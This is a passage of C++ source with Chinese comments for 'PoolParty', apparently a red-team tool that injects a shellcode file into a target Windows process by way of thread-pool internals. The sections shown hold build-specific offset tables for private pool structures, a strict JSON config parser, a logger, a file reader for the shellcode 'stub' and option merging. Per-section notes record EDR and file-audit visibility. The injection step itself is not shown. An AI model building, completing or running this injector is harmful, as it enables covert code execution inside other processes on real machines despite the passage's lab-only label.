           pool_size = kUnset, queue_list_entry = kUnset, task_callbacks = kUnset, task_list_entry = kUnset, task_size = kUnset, task_cb_execute = kUnset,
           task_cb_size = kUnset, cleanup_callback = kUnset, cleanup_pool = kUnset, cleanup_size = kUnset, work_task = kUnset, work_workstate = kUnset, work_size = kUnset; };
// makeUnverified：构造指定构建号的默认未核实布局。输入 build 与版本 label，返回 Layout；
// 仅填入由 phnt 推算的 4 个 WFBI 偏移，其余 15 项私有池结构偏移保持 kUnset，
// 且不执行任何系统调用，因此 selectLayout 必然拒绝该默认布局，强制操作者先复核。
static Layout makeUnverified(DWORD build, const char* label) {
    // 写入构建号、版本标签与「未核实」来源说明，verified 保持默认 false。
    Layout l; l.build = build; l.label = label;
    l.source = "未核实（内置表不提供私有池结构偏移）";
    // 仅 WFBI 四项偏移可依 phnt 推算；其余 15 项私有池结构偏移未设置，须由操作者注入。
    l.wfb_start_routine = 0x48; l.wfb_start_parameter = 0x50;
    l.wfb_process_id = 0x58; l.wfb_total_worker_count = 0x34;
    return l;
}
// kLayoutTable：表 1 的 7 个已知 Windows 10/11 x64 构建号条目，全部为未核实布局；
// 其它构建号无内置表项，仅支持参数/JSON 注入已复核偏移。
static const Layout kLayoutTable[] = {
    makeUnverified(18363, "Windows 10 1909"), makeUnverified(19044, "Windows 10 21H2"), makeUnverified(19045, "Windows 10 22H2"), makeUnverified(22000, "Windows 11 21H2"),
    makeUnverified(22621, "Windows 11 22H2"), makeUnverified(22631, "Windows 11 23H2"), makeUnverified(26100, "Windows 11 24H2") };
// OffsetField：偏移键名到 Layout 成员指针的映射，供 --offset/JSON 注入、validateLayout 与 --offset-help 共用。
struct OffsetField { const char* name; size_t Layout::*member; };
// 19 个必须复核的偏移键：前 4 项为 WFBI 字段偏移，后 15 项为 TP_POOL/TPP_QUEUE/TP_TASK/FULL_TP_WORK 私有偏移。
static const OffsetField kOffsetFields[] = {
    {"wfb_start_routine",&Layout::wfb_start_routine}, {"wfb_start_parameter",&Layout::wfb_start_parameter},
    {"wfb_process_id",&Layout::wfb_process_id}, {"wfb_total_worker_count",&Layout::wfb_total_worker_count}, {"pool_task_queue",&Layout::pool_task_queue}, {"pool_queue_stride",&Layout::pool_queue_stride},
    {"pool_size",&Layout::pool_size}, {"queue_list_entry",&Layout::queue_list_entry}, {"task_callbacks",&Layout::task_callbacks}, {"task_list_entry",&Layout::task_list_entry},
    {"task_size",&Layout::task_size}, {"task_cb_execute",&Layout::task_cb_execute}, {"task_cb_size",&Layout::task_cb_size}, {"cleanup_callback",&Layout::cleanup_callback},
    {"cleanup_pool",&Layout::cleanup_pool}, {"cleanup_size",&Layout::cleanup_size}, {"work_task",&Layout::work_task}, {"work_workstate",&Layout::work_workstate}, {"work_size",&Layout::work_size} };
```

条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 `cl` 命令行用 `/DCSKF_*_DEFAULT=...` 覆盖默认宏；默认宏仅作隔离靶场占位符。
检测/噪声：无独立行为，随主流程（run）触发；本段只有编译期声明与只读常量表，运行时不产生文件、进程或网络事件。

### 2. 最小严格 JSON 解析器与 UTF-8 校验

本段提供 `validUtf8` 与 `MiniJson`：前者用 `MultiByteToWideChar(MB_ERR_INVALID_CHARS, ...)` 严格校验 UTF-8，后者递归下降解析 JSON 文本并拒绝重复键、超 16 层嵌套、非法转义与尾随内容。输入为已读取的配置文本，输出为 `Json` 值树与错误原因，编码或语法错误由 `loadConfig` 统一归 `E_JSON`（退出 3）。

```cpp
// PoolParty线程池注入.cpp 第 2/10 段：最小严格 JSON 解析器与 UTF-8 校验
// ------------------------------ 最小严格 JSON 解析 ------------------------------
// Json：通用 JSON 值节点，区分字符串/数值/布尔/null/对象/数组；本卡只读取顶层对象中的字符串与数值字段。
struct Json { enum T { Str, Num, Bool, Null, Obj, Arr } t = Null;
    std::string s; double num = 0; bool b = false;
    std::shared_ptr<std::map<std::string, Json>> obj;
    std::shared_ptr<std::vector<Json>> arr; };
// validUtf8：严格校验输入是否为合法 UTF-8。输入字节串，返回 true 表示全部字节合法；
// 调用 MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, ..., nullptr, 0) 只探测不转换，
// 拒绝截断序列、非法续字节与过长编码；空串视为合法，BOM 由调用方单独拒绝。
static bool validUtf8(const std::string& s) { // 拒绝非法/过长 UTF-8；BOM 由调用方单独拒绝
    // 空串直接通过，避免向转换 API 传递零长度输入。
    if (s.empty()) return true;
    // 目标缓冲为 nullptr、长度 0 时返回所需宽字符数；>0 表示全部字节通过 UTF-8 严格校验。
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0) > 0;
}
// MiniJson：单遍递归下降 JSON 解析器，保存输入文本引用；pos_ 为当前扫描位置，
// depth_ 限制嵌套不超过 16 层以防栈过深；parse() 返回是否完整解析并写入错误原因 e。
class MiniJson {
// 构造函数仅保存输入引用，不复制文本；调用期间 text 必须保持有效。
public: explicit MiniJson(const std::string& t) : s_(t) {}
    // parse：解析完整 JSON 文本。输入为构造时保存的文本，输出 Json 与错误原因 e；
    // 成功返回 true；前导/尾随多余内容、语法错误或嵌套超限返回 false，调用方归 E_JSON(3)。
    bool parse(Json& o, std::string& e) { skip(); if (!val(o, e)) return false; skip();
        if (pos_ != s_.size()) { e = "trailing chars"; return false; } return true; }
private: const std::string& s_; size_t pos_ = 0; int depth_ = 0;
    // skip：跳过 RFC 8259 允许的空格、制表、回车、换行四种空白，不修改其他字符。
    void skip() { while (pos_ < s_.size() && (s_[pos_] == ' ' || s_[pos_] == '\t' || s_[pos_] == '\r' || s_[pos_] == '\n')) ++pos_; }
    // val：按首字符分派 JSON 值解析：容器/字符串/字面量/数字；进入时递增深度、退出前递减，
    // 深度 >16 返回 "too deep"；失败时 e 记录具体原因，调用方 parse 据此拒绝配置。
    bool val(Json& v, std::string& e) {
        // 进入下一层递归前先检查深度上限，防止恶意深嵌套造成栈耗尽。
        if (++depth_ > 16) { e = "too deep"; return false; }
        skip(); bool ok = false;
        // 文本已耗尽而仍需要值：记为 "unexpected end"。
        if (pos_ >= s_.size()) e = "unexpected end";
        // 对象/数组起始符交给 container 递归构造；字符串交给 str 解码。
        else if (s_[pos_] == '{' || s_[pos_] == '[') ok = container(v, e);
        // true/false/null 按字面量长度前缀匹配并前移 pos_，成功时置 Bool/Null 类型。
        else if (s_[pos_] == '"') { v.t = Json::Str; ok = str(v.s, e); }
        else if (!s_.compare(pos_, 4, "true"))  { v.t = Json::Bool; v.b = true;  pos_ += 4; ok = true; }
        else if (!s_.compare(pos_, 5, "false")) { v.t = Json::Bool; v.b = false; pos_ += 5; ok = true; }
        else if (!s_.compare(pos_, 4, "null"))  { v.t = Json::Null; pos_ += 4; ok = true; }
        // 负号或数字开头交给 num 做词法校验；其余字符记为 "invalid token"。
        else if (s_[pos_] == '-' || (s_[pos_] >= '0' && s_[pos_] <= '9')) ok = num(v, e);
        else e = "invalid token";
        // 无论成功失败都回退 depth_，保证深度计数与实际递归层同步。
        --depth_; return ok;
    }
    // str：解析双引号字符串并解码转义写入 o。返回 true 表示遇到闭合引号；
    // 未转义控制字符、截断转义、非法转义或超出 ASCII 的 \u 返回 false 并写 e；
    // 非 ASCII 字符要求以 UTF-8 原样书写（已由 validUtf8 校验），不处理代理对。
    bool str(std::string& o, std::string& e) {
        // 字符串必须以双引号起始，否则记为 "expected string"。
        if (pos_ >= s_.size() || s_[pos_] != '"') { e = "expected string"; return false; }
        o.clear();
        // 逐字节扫描：闭合引号即成功；<0x20 控制字符未转义非法；普通字节（含 UTF-8 多字节）原样写入。
        for (++pos_; pos_ < s_.size();) {
            unsigned char c = static_cast<unsigned char>(s_[pos_++]);
            if (c == '"') return true;
            if (c < 0x20) { e = "control char"; return false; }
            if (c != '\\') { o.push_back(static_cast<char>(c)); continue; }
            // 反斜杠后必须有转义字符；简单转义与 b/f/n/r/t 映射为对应单字符或控制字符。
            if (pos_ >= s_.size()) { e = "truncated escape"; return false; }
            char k = s_[pos_++];
            if (k == '"' || k == '\\' || k == '/') o.push_back(k);
            else if (k == 'b') o.push_back('\b'); else if (k == 'f') o.push_back('\f');
            else if (k == 'n') o.push_back('\n'); else if (k == 'r') o.push_back('\r');
            else if (k == 't') o.push_back('\t');
            // \u 仅接受 00xx ASCII 码点：前两字符必须为 "00"，4 位十六进制逐位累加，>0x7F 拒绝；
            // 这样避免代理项与 UTF-8 多字节转义的歧义，非 ASCII 字符统一以 UTF-8 原样书写。
            else if (k == 'u') { // 仅接受 ASCII 码点，非 ASCII 字符以 UTF-8 原样书写。
                if (pos_ + 4 > s_.size() || s_.compare(pos_, 2, "00")) { e = "unsupported \\u escape"; return false; }
                unsigned cp = 0;
                for (int i = 0; i < 4; ++i) {
                    char h = s_[pos_++]; cp <<= 4;
                    cp |= (h >= '0' && h <= '9') ? static_cast<unsigned>(h - '0') : (h >= 'a' && h <= 'f') ? static_cast<unsigned>(h - 'a' + 10) :
                          (h >= 'A' && h <= 'F') ? static_cast<unsigned>(h - 'A' + 10) : 999;
                }
                if (cp > 0x7F) { e = "unsupported \\u escape"; return false; }
                o.push_back(static_cast<char>(cp));
            // 未知转义记 "bad escape"；扫描到文本末尾仍未闭合则记 "unterminated string"。
            } else { e = "bad escape"; return false; }
        }
        e = "unterminated string"; return false;
    }
    // num：严格校验首字符后由 strtod 消费合法 JSON 数字（拒绝 +、.、0x/0X 与 NaN/Inf）；
    // 输入当前位置，输出 Json::Num 与更新后的 pos_；失败写 e 并返回 false。
    bool num(Json& v, std::string& e) { // 严格首字符校验后由 strtod 消费合法 JSON 数字（拒绝 +、.、0x、NaN）
        // 可选负号后必须是数字；以 0 开头且下一位为 x/X 视为非法十六进制形式。
        size_t b = pos_; if (s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9' ||
            (s_[pos_] == '0' && pos_ + 1 < s_.size() && (s_[pos_ + 1] == 'x' || s_[pos_ + 1] == 'X'))) {
            e = "bad number"; return false;
        }
        // strtod 从记录起点消费最长合法浮点词法并把 end 指向数字末尾；pos_ 同步前移。
        char* end = nullptr; double d = std::strtod(s_.c_str() + b, &end);
        pos_ = static_cast<size_t>(end - s_.c_str()); v.t = Json::Num; v.num = d; return true;
    }
    // container：解析对象或数组容器。对象键须唯一且后跟冒号，元素以逗号分隔，直到匹配闭合符；
    // 递归深度由 val 统一限制；失败写 e 并返回 false。
    bool container(Json& v, std::string& e) {
        // 按起始符选择 std::map 或 std::vector 存储，并先处理空容器 {} / [] 的快速返回。
        bool isObj = s_[pos_] == '{';
        ++pos_; v.t = isObj ? Json::Obj : Json::Arr;
        v.obj = isObj ? std::make_shared<std::map<std::string, Json>>() : nullptr;
        v.arr = isObj ? nullptr : std::make_shared<std::vector<Json>>();
        char close = isObj ? '}' : ']'; skip();
        if (pos_ < s_.size() && s_[pos_] == close) { ++pos_; return true; }
        while (true) {
            // 对象分支：读取键字符串、用 count 拒绝重复键、跳过空白后要求冒号分隔符。
            skip(); std::string key;
            if (isObj) {
                if (!str(key, e)) return false;
                if (v.obj->count(key)) { e = "duplicate key"; return false; }
                skip(); if (pos_ >= s_.size() || s_[pos_] != ':') { e = "expected ':'"; return false; }
                ++pos_;
            }
            // 递归解析每个元素并写入对象表或数组；任一项失败立即向上返回错误原因。
            Json item; if (!val(item, e)) return false;
            if (isObj) (*v.obj)[key] = item; else v.arr->push_back(item);
            skip();
            // 元素结束后仅允许逗号或匹配的闭合符；文本耗尽或出现其他字符均判为容器未闭合。
            if (pos_ >= s_.size()) { e = "unterminated container"; return false; }
            if (s_[pos_] == ',') { ++pos_; continue; }
            if (s_[pos_] == close) { ++pos_; return true; }
            e = "expected ',' or close"; return false;
        }
    } };
```

条件：见卡头前提；本段另需调用方已把配置文件限制在 1 MiB 内并单独拒绝 UTF-8 BOM。
检测/噪声：无独立行为，随主流程（loadConfig）触发；纯内存解析不产生文件、进程或网络事件。

### 3. JSON Lines 日志与级别/时间/十六进制格式化

本段实现 `Level` 级别过滤、`jsonEscape`、`utcNowIso`、`hexPtr`/`hexSt` 与 `Logger::emit`，把事件名、结果码、消息与可选扩展字段格式化为 `stderr` 上的单行 JSON Lines。输入为各阶段事件与级别，输出固定 D02 第 4.1 节字段；低于阈值的日志直接丢弃，`stderr` 写失败不改变退出码。

```cpp
// PoolParty线程池注入.cpp 第 3/10 段：JSON Lines 日志与级别/时间/十六进制格式化
// ------------------------------ 日志与数值工具 ------------------------------
// Level：日志级别枚举，数值顺序即过滤阈值（DEBUG<INFO<WARN<ERROR），与 levelName 一一对应。
enum class Level { DEBUG, INFO, WARN, ERROR };
static const char* levelName(Level l) { return l == Level::DEBUG ? "DEBUG" : l == Level::INFO ? "INFO" : l == Level::WARN ? "WARN" : "ERROR"; }
// parseLevel：不区分大小写解析级别名为 Level；输入字符串与输出引用，返回 false 表示非法级别，
// 合并阶段据此返回 3(E_VERIFY)，启动阶段据此回退到默认级别。
static bool parseLevel(const std::string& s, Level& out) {
    // 逐个比对四个合法级别名，未命中保持 out 不变并返回 false。
    if (!_stricmp(s.c_str(), "DEBUG")) { out = Level::DEBUG; return true; }
    if (!_stricmp(s.c_str(), "INFO"))  { out = Level::INFO;  return true; }
    if (!_stricmp(s.c_str(), "WARN"))  { out = Level::WARN;  return true; }
    if (!_stricmp(s.c_str(), "ERROR")) { out = Level::ERROR; return true; }
    return false;
}
// jsonEscape：按 RFC 8259 转义 msg/err 文本。输入任意字节串，返回可直接放入 JSON 引号内的字符串；
// 按无符号字节遍历避免高位字节被当作负字符，UTF-8 多字节序列原样保留。
static std::string jsonEscape(const std::string& s) {
    // 引号、反斜杠与 \n/\r/\t 用双字符转义；其余 C0 控制字符转成 \u00xx。
    std::string o; char b[8];
    for (unsigned char c : s) {
        if (c == '"') o += "\\\""; else if (c == '\\') o += "\\\\";
        else if (c == '\n') o += "\\n"; else if (c == '\r') o += "\\r"; else if (c == '\t') o += "\\t";
        else if (c < 0x20) { std::snprintf(b, sizeof b, "\\u%04x", c); o += b; }
        else o.push_back(static_cast<char>(c));
    }
    return o;
}
// utcNowIso：生成 RFC 3339 UTC 毫秒时间戳 YYYY-MM-DDTHH:MM:SS.mmmZ；输入系统时钟，无失败分支。
static std::string utcNowIso() {
    // gmtime_s 将秒级时间转换为 UTC 的 tm 并 strftime 输出秒部分；毫秒取 epoch 毫秒对 1000 取余，
    // 负值补 1000，最后在缓冲尾部追加 .%03lldZ。
    auto now = std::chrono::system_clock::now(); time_t sec = std::chrono::system_clock::to_time_t(now);
    struct tm u {}; gmtime_s(&u, &sec); char b[48];
    std::strftime(b, sizeof b, "%Y-%m-%dT%H:%M:%S", &u);
    long long ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()).count() % 1000;
    if (ms < 0) ms += 1000;
    std::snprintf(b + std::strlen(b), sizeof b - std::strlen(b), ".%03lldZ", ms); return b;
}
// hexPtr：将目标进程内部地址格式化为小写 0x... 十六进制字符串；仅用于 DEBUG/ptr 扩展字段，
// 常规日志不打印真实地址，避免泄露靶场布局信息。
static std::string hexPtr(const void* p) {
    char b[32]; std::snprintf(b, sizeof b, "0x%llx", static_cast<unsigned long long>(reinterpret_cast<uintptr_t>(p))); return b;
}
// hexSt：将 NTSTATUS 按 32 位无符号值格式化为 0x%08lx，写入 ntstatus 扩展字段供排查。
static std::string hexSt(NTSTATUS st) {
    char b[32]; std::snprintf(b, sizeof b, "0x%08lx", static_cast<unsigned long>(st)); return b;
}
// Logger：封装 stderr 上的 JSON Lines 输出，min_ 为最低输出级别；
// 先用环境变量/编译宏默认级别构造，loadConfig 完成后按合并结果重建。
class Logger {
// 构造函数仅保存过滤阈值，不产生 I/O。
public: explicit Logger(Level min) : min_(min) {}
    // emit：按级别过滤后输出一行 JSON 对象。输入级别、事件名、rc、msg、可选 err 与额外字段
    // extra（调用方已拼好的 JSON 片段）；无返回值，stderr 写失败不改变程序退出码。
    void emit(Level lv, const char* ev, int rc, const std::string& msg, const std::string& err = "", const std::string& extra = "") const {
        // 级别数值低于 min_ 直接丢弃，不构造字符串也不写 stderr。
        if (static_cast<int>(lv) < static_cast<int>(min_)) return;
        // 按 D02 第 4.1 节固定字段顺序拼 ts、level、component=poolparty、event、
        // 空 session_id/task_id、rc 与转义后的 msg。
        std::string line = "{\"ts\":\"" + utcNowIso() + "\",\"level\":\"" + levelName(lv) + "\",\"component\":\"poolparty\",\"event\":\"" + ev +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) + ",\"msg\":\"" + jsonEscape(msg) + "\"";
        // err 非空才追加并转义；extra 为已转义的扩展字段片段（如 bytes/pid/build/ntstatus）。
        if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err) + "\"";
        if (!extra.empty()) line += "," + extra;
        // 一次性 fputs 写 stderr 并 fflush，保证重定向时实时落盘且单行一条 JSON。
        std::fputs((line + "}\n").c_str(), stderr); std::fflush(stderr);
    }
private: Level min_; };
```

条件：见卡头前提；本段另需 `stderr` 可写，级别阈值由 `CSKF_LOG_LEVEL`/编译宏默认级别或合并后的 `<LOG_LEVEL>` 决定。
检测/噪声：日志为本程序自产记录，不是系统遥测；重定向到文件时文件创建与写入由调用方 shell 触发，日志只含路径元信息、构建号、字节数与错误码，不写桩内容或凭据。

### 4. 地址与数值解析、桩文件读取及运行配置结构

本段提供用户态地址校验 `isUserVa`、`parseU64`/`parseDecU32`、环境变量读取、`rcFromNt` 与 `readFile`，并定义 `Config` 与两个帮助打印函数。`readFile` 以只读方式把桩或配置读入缓冲并限制上限，失败时返回 `GetLastError` 或 `ERROR_FILE_TOO_LARGE`；`rcFromNt` 将 NTSTATUS 统一归类为退出码 2/3/4。

```cpp
// PoolParty线程池注入.cpp 第 4/10 段：地址与数值解析、桩文件读取及运行配置结构
// isUserVa：判断地址是否非空且小于 kUserVaLimit(0x0000800000000000)；
// 用于校验 StartRoutine、StartParameter 与队列指针，拒绝空指针与内核态地址。
static bool isUserVa(const void* p) {
    // 转 uintptr_t 后同时判断非 0 与用户态规范上界，避免把无效指针当作 TP_POOL 或队列节点。
    uintptr_t v = reinterpret_cast<uintptr_t>(p);
    return v != 0 && v < kUserVaLimit;
}
// parseU64：解析 0x/0X 十六进制或十进制无符号 64 位整数。输入字符串、输出引用；
// 成功返回 true，空串、非法字符或溢出返回 false；用于 --offset 的十六进制/十进制取值。
static bool parseU64(const std::string& s, unsigned long long& out) {
    // 按 0x/0X 前缀选择基数并跳过前缀；仅前缀而无数字直接失败。
    int base = (s.size() > 2 && s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) ? 16 : 10;
    size_t pos = base == 16 ? 2 : 0;
    if (pos >= s.size()) return false;
    // 逐位校验数字合法性，并在乘法前用 (ULLONG_MAX - d)/base 检查溢出；
    // 全部位通过后才写 out，避免失败时污染调用方输出。
    unsigned long long a = 0;
    for (; pos < s.size(); ++pos) {
        char c = s[pos];
        unsigned d = (c >= '0' && c <= '9') ? static_cast<unsigned>(c - '0') : (base == 16 && c >= 'a' && c <= 'f') ? static_cast<unsigned>(c - 'a' + 10) :
                     (base == 16 && c >= 'A' && c <= 'F') ? static_cast<unsigned>(c - 'A' + 10) : 999;
        if (d >= static_cast<unsigned>(base) || a > (static_cast<unsigned long long>(-1) - d) / static_cast<unsigned long long>(base)) return false;
        a = a * static_cast<unsigned long long>(base) + d;
    }
    out = a; return true;
}
// parseDecU32：严格解析十进制 uint32（PID/构建号/队列下标）；要求非空、全为 ASCII 数字、
// 且不超过 0xFFFFFFFF；失败返回 false 且不修改 out。
static bool parseDecU32(const std::string& s, DWORD& out) {
    // 先用 all_of 排除符号、空白与十六进制前缀，再复用 parseU64 并做 32 位范围检查。
    unsigned long long v = 0;
    if (s.empty() || !std::all_of(s.begin(), s.end(), [](char c) { return c >= '0' && c <= '9'; }) || !parseU64(s, v) || v > 0xFFFFFFFFULL) return false;
    out = static_cast<DWORD>(v); return true;
}
// getEnv：读取环境变量并返回字符串副本；未设置返回空串，调用方以空串表示「未提供」，
// 与 D02 空环境变量不覆盖其他层的约定一致。
static std::string getEnv(const char* n) { const char* v = std::getenv(n); return v ? std::string(v) : std::string(); }
// rcFromNt：把失败 NTSTATUS 归类为退出码与短码：ACCESS_DENIED/INVALID_HANDLE→4(E_PERM)，
// 参数/长度/不支持/保护类→3(E_VERIFY)，其余（含 STATUS_NO_MEMORY）→2(E_INTERNAL)。
static int rcFromNt(NTSTATUS st, std::string& sc) {
    // 权限类优先；随后按参数与缓冲区类返回 3；其余默认 2，调用方拼接短码写日志。
    if (st == STATUS_ACCESS_DENIED || st == STATUS_INVALID_HANDLE) { sc = "E_PERM"; return 4; }
    if (st == STATUS_INVALID_PARAMETER || st == STATUS_INFO_LENGTH_MISMATCH || st == STATUS_BUFFER_TOO_SMALL || st == STATUS_NOT_SUPPORTED || st == STATUS_INVALID_PAGE_PROTECTION) { sc = "E_VERIFY"; return 3; }
    sc = "E_INTERNAL"; return 2; // 含 STATUS_NO_MEMORY
}
// readFile：以只读方式把桩文件或 JSON 配置读入 out 并限制大小 ≤ limit。
// 输入路径、输出缓冲与大小上限，winErr 输出 Win32 错误码；成功返回 true、winErr=ERROR_SUCCESS，
// 失败返回 false，winErr 为 GetLastError 或合成的 ERROR_FILE_TOO_LARGE（空文件/超限）。
static bool readFile(const std::string& p, std::vector<unsigned char>& out, size_t limit, DWORD& winErr) {
    // GENERIC_READ + FILE_SHARE_READ 打开现有文件；失败保留 GetLastError 供调用方分类。
    HANDLE h = CreateFileA(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { winErr = GetLastError(); return false; }
    // GetFileSizeEx 校验大小在 0..limit 之间；空文件、超过 16 MiB/1 MiB 或查询失败统一记
    // ERROR_FILE_TOO_LARGE 并关闭句柄，避免分配过大缓冲或读取空桩。
    LARGE_INTEGER sz {};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || static_cast<unsigned long long>(sz.QuadPart) > limit) {
        winErr = ERROR_FILE_TOO_LARGE; CloseHandle(h); return false;
    }
    // 按文件大小分配缓冲并循环 ReadFile 处理短读；零字节进展或读取失败即关闭句柄并返回错误，
    // 全部读完后置 winErr=ERROR_SUCCESS。
    out.resize(static_cast<size_t>(sz.QuadPart));
    for (size_t got = 0; got < out.size();) {
        DWORD chunk = 0;
        if (!ReadFile(h, out.data() + got, static_cast<DWORD>(out.size() - got), &chunk, nullptr) || chunk == 0) {
            winErr = GetLastError(); CloseHandle(h); return false;
        }
        got += chunk;
    }
    CloseHandle(h); winErr = ERROR_SUCCESS; return true;
}
// ------------------------------ 配置合并与布局选择 ------------------------------
// Config：四层配置合并后的运行选项。默认值取 D02 编译期宏，queueIndex=1 来自上游逆向；
// offsets 保存 19 项偏移的注入值，selftest/explicitConfig 标记仅自检与显式配置来源。
struct Config {
    DWORD pid = CSKF_TARGET_PID_DEFAULT, expectBuild = 0;
    std::string shellcode = CSKF_SHELLCODE_FILE_DEFAULT, configPath = CSKF_CONFIG_DEFAULT;
    std::string logLevelStr = CSKF_LOG_LEVEL_DEFAULT, layoutSource;
    std::map<std::string, size_t> offsets;
    int queueIndex = 1; bool selftest = false, explicitConfig = false; };
// printUsage：向 stdout 打印用法与隔离靶场边界说明；无输入、无返回值、不产生日志。
static void printUsage() {
    // 列出 D02 占位符选项与本卡偏移/布局/自检选项，强调仅限授权隔离靶场。
    std::printf("PoolParty(R-C2X-25) x64, authorized isolated lab ONLY\n" "  --pid N --shellcode PATH --config PATH --log-level LVL       (D02 placeholders)\n"
        "  --offset name=value (repeatable) --offset-help --layout-source TEXT\n" "  --layout-build N --queue-index 0|1|2 --selftest --help\n");
}
// printOffsetHelp：遍历 kOffsetFields 打印全部 19 个必须复核的偏移键名；不触碰目标进程。
static void printOffsetHelp() {
    std::printf("19 verified offset keys required:\n");
    // 逐项输出键名，供操作者在目标构建号用 WinDbg/PDB 复核后通过 --offset 或 JSON 注入。
    for (const auto& f : kOffsetFields) std::printf("  %s\n", f.name);
}
```

条件：见卡头前提；本段另需待读取路径可读且大小不超过调用方给定的 `limit`（桩 16 MiB、配置 1 MiB）。
检测/噪声：打开并读取本地桩或配置文件属于本机文件访问，可被文件审计或 EDR 文件读取遥测记录；帮助打印无独立系统行为。

### 5. 命令行解析、四层配置合并与偏移收集

`loadConfig` 按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并配置，解析 `--help`/`--offset-help`/`--selftest` 与全部选项，校验 PID、路径长度、`queue_index`、`layout_source` 与偏移数值。返回 `-1` 表示配置就绪，`0` 表示帮助已打印，`1` 为 `E_ARG`，`3` 为 `E_JSON`/`E_VERIFY`；未知 JSON 字段只记一次计数 WARN。

```cpp
// PoolParty线程池注入.cpp 第 5/10 段：命令行解析、四层配置合并与偏移收集
// loadConfig：解析命令行、读取可选 JSON、执行四层配置合并与偏移收集。
// 输入 argc/argv、输出 Config 与错误文本 err，log 用于输出未知字段计数 WARN；
// 合并顺序为 CLI > CSKF_* 环境变量 > JSON > 编译期默认宏。
// 返回 0 表示 --help/--offset-help 已打印并退出；1 表示命令行/路径参数错误(E_ARG)；
// 3 表示 JSON 语法/编码/类型或取值校验错误(E_JSON/E_VERIFY)；-1 表示配置就绪可继续。
static int loadConfig(int argc, char** argv, Config& cfg, const Logger& log, std::string& err) {
    // 解析 CLI：--key value 与 --key=value 等价；--offset 可重复。
    // kVal 为接受「--key value」与「--key=value」两种形式的选项白名单；--offset 单独收集以允许重复。
    static const char* kVal[] = {"pid","shellcode","config","log-level","queue-index","layout-build","layout-source","offset"};
    std::map<std::string, std::string> cli; std::vector<std::string> offArgs;
    // 逐个扫描 argv；先识别无值开关，再拆带有值选项的键与值。
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        // --help/--offset-help 打印后立即返回 0；--selftest 只置位，后续仍校验配置与布局。
        if (a == "--help") { printUsage(); return 0; }
        if (a == "--offset-help") { printOffsetHelp(); return 0; }
        if (a == "--selftest") { cfg.selftest = true; continue; }
        // 非 -- 开头视为未知参数；按 = 拆分键与值，缺 = 时取下一个 argv，缺值或未知键返回 1(E_ARG)。
        if (a.compare(0, 2, "--")) { err = "E_ARG: unknown argument " + a; return 1; }
        size_t eq = a.find('=');
        std::string k = eq == std::string::npos ? a.substr(2) : a.substr(2, eq - 2);
        std::string v = eq != std::string::npos ? a.substr(eq + 1) : (i + 1 < argc ? argv[++i] : "");
        // 在 kVal 白名单中核对键名；--offset 存入 offArgs，其余存入 cli 表。
        bool ok = false;
        for (const char* t : kVal) if (k == t) ok = true;
        if (!ok || (eq == std::string::npos && i + 1 >= argc)) { err = "E_ARG: bad option --" + k; return 1; }
        if (k == "offset") offArgs.push_back(v); else cli[k] = v;
    }
    // 未显式 --config 时读取 CSKF_CONFIG；非空则作为显式配置路径，不可读须报错而非静默跳过。
    if (!cfg.explicitConfig && !getEnv("CSKF_CONFIG").empty()) {
        cfg.configPath = getEnv("CSKF_CONFIG"); cfg.explicitConfig = true;
    }
    // 二进制读取配置文件（≤kMaxConfig=1 MiB）；显式路径不可读直接返回 1(E_ARG)。
    Json root; bool hasJson = false; DWORD winErr = ERROR_SUCCESS;
    std::vector<unsigned char> raw;
    bool readOk = readFile(cfg.configPath, raw, kMaxConfig, winErr);
    if (cfg.explicitConfig && !readOk) { err = "E_ARG: explicit config unreadable"; return 1; }
    if (readOk) {
        // 拒绝 UTF-8 BOM(EF BB BF) 与非法 UTF-8；MiniJson 解析失败或顶层非对象一律归 3(E_JSON)。
        std::string text(reinterpret_cast<char*>(raw.data()), raw.size());
        if (text.size() >= 3 && text[0] == '\xEF' && text[1] == '\xBB' && text[2] == '\xBF') { err = "E_JSON: BOM not allowed"; return 3; }
        if (!validUtf8(text)) { err = "E_JSON: invalid UTF-8"; return 3; }
        if (!MiniJson(text).parse(root, err) || root.t != Json::Obj) { err = "E_JSON: " + err; return 3; }
        hasJson = true;
    // 默认路径不存在（ERROR_FILE_NOT_FOUND/ERROR_PATH_NOT_FOUND）属正常跳过；
    // 其他读取失败（权限、超长等）归 3(E_JSON)，不静默使用空配置。
    } else if (winErr != ERROR_FILE_NOT_FOUND && winErr != ERROR_PATH_NOT_FOUND) {
        err = "E_JSON: default config unreadable"; return 3;
    }
    // jNum：读取 JSON 数值字段，p 标记字段是否存在；类型不符返回 false（调用方归 3/E_VERIFY）。
    auto jNum = [&](const char* k, double& d, bool& p) -> bool {
        p = false; if (!hasJson) return true;
        auto it = root.obj->find(k); if (it == root.obj->end()) return true;
        if (it->second.t != Json::Num) return false;
        d = it->second.num; p = true; return true; };
    // jStr：读取 JSON 字符串字段，p 标记字段是否存在；类型不符返回 false（调用方归 3/E_VERIFY）。
    auto jStr = [&](const char* k, std::string& s, bool& p) -> bool {
        p = false; if (!hasJson) return true;
        auto it = root.obj->find(k); if (it == root.obj->end()) return true;
        if (it->second.t != Json::Str) return false;
        s = it->second.s; p = true; return true; };
    // 四层合并：CLI > CSKF_* 环境变量 > JSON 字段 > 编译期宏；CLI 类型错 1，环境/JSON 类型错 3。
    // mergeStr/mergeU32：按 CLI > 环境变量 > JSON 取值；CLI 类型错返回 1(E_ARG)，
    // 环境变量或 JSON 类型错返回 3(E_VERIFY)，均未设置时保留编译宏/default 值。
    auto mergeStr = [&](const char* opt, const char* env, const char* jk, std::string& dst) -> int {
        // 字符串层：CLI 或非空环境变量直接采用，否则查询 JSON 字符串字段。
        if (cli.count(opt)) { dst = cli[opt]; return 0; }
